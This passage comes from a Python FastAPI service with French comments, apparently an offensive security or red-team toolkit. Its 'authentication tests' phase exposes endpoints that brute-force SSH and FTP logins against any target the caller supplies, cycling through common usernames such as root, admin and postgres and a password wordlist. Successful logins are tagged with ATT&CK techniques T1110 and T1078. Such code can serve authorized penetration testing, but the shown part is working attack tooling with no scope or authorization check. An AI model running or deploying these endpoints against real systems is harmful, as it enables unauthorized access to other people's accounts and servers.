                              env={**os.environ, "LC_ALL": "C", "PYTHONUNBUFFERED": "1"})
        output = (proc.stdout or "") + "\n" + (proc.stderr or "")

        # Extraction des résultats de la sortie texte
        lines = output.split("\n")
        result_rows = []
        in_result = False
        for line in lines:
            stripped = line.strip()
            if stripped.startswith("[*]"):
                parts = stripped.replace("[*] ", "").split(",")
                result_rows.append(parts)

        return {
            "url": url,
            "query": query,
            "status": "completed",
            "results": result_rows,
            "raw_output": output[-2000:] if len(output) > 2000 else output
        }

    except subprocess.TimeoutExpired:
        raise HTTPException(status_code=504, detail="Timeout dépassé (120s)")
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))
    finally:
        shutil.rmtree(out_dir, ignore_errors=True)


# ==================== PHASE 2 — TESTS D'AUTHENTIFICATION ====================

COMMON_USERNAMES = [
    "root", "admin", "user", "test", "guest", "ftp", "demo",
    "administrator", "pi", "ubuntu", "debian", "kali", "vagrant",
    "oracle", "postgres", "sa", "tomcat", "jenkins", "gitlab",
    "www", "web", "backup", "support", "info", "manager",
]

class AuthRequest(BaseModel):
    target: str
    port: int
    username: Optional[str] = None
    wordlist: Optional[list[str]] = None

@app.post("/auth/ssh")
def auth_ssh(req: AuthRequest):
    usernames = [req.username] if req.username else COMMON_USERNAMES
    passwords = req.wordlist if req.wordlist else COMMON_PASSWORDS
    results = []
    found = False

    for user in usernames:
        for pwd in passwords[:30]:
            try:
                client = paramiko.SSHClient()
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                client.connect(req.target, port=req.port, username=user, password=pwd, timeout=3)
                client.close()
                results.append({"username": user, "password": pwd, "success": True})
                found = True
                break
            except (paramiko.AuthenticationException, EOFError):
                pass
            except Exception:
                break
        if found:
            break

    if found:
        flag_technique("T1110", f"ssh:{req.target}:{req.port}")
        flag_technique("T1078", f"ssh:{req.target}:{req.port}")

    return {
        "target": req.target,
        "port": req.port,
        "service": "SSH",
        "success": found,
        "attempts": len(usernames) * min(len(passwords), 30),
        "results": results
    }


@app.post("/auth/ftp")
def auth_ftp(req: AuthRequest):
    usernames = [req.username] if req.username else COMMON_USERNAMES
    passwords = req.wordlist if req.wordlist else COMMON_PASSWORDS
    results = []
    found = False

    for user in usernames:
        for pwd in passwords[:50]:
            try:
                ftp = ftplib.FTP()
                ftp.connect(req.target, req.port, timeout=3)
                try:
                    ftp.login(user, pwd)
                except ftplib.error_perm:
                    try: ftp.close()
                    except: pass
                    continue
                except Exception:
                    try: ftp.close()
                    except: pass
                    break
                try: ftp.quit()
                except: pass
                results.append({"username": user, "password": pwd, "success": True})
                found = True
                break
            except Exception:
                break
        if found:
            break

    if found:
        flag_technique("T1110", f"ftp:{req.target}:{req.port}")
        flag_technique("T1078", f"ftp:{req.target}:{req.port}")

    return {
        "target": req.target,
        "port": req.port,
        "service": "FTP",
        "success": found,
        "attempts": len(usernames) * min(len(passwords), 50),
        "results": results
    }
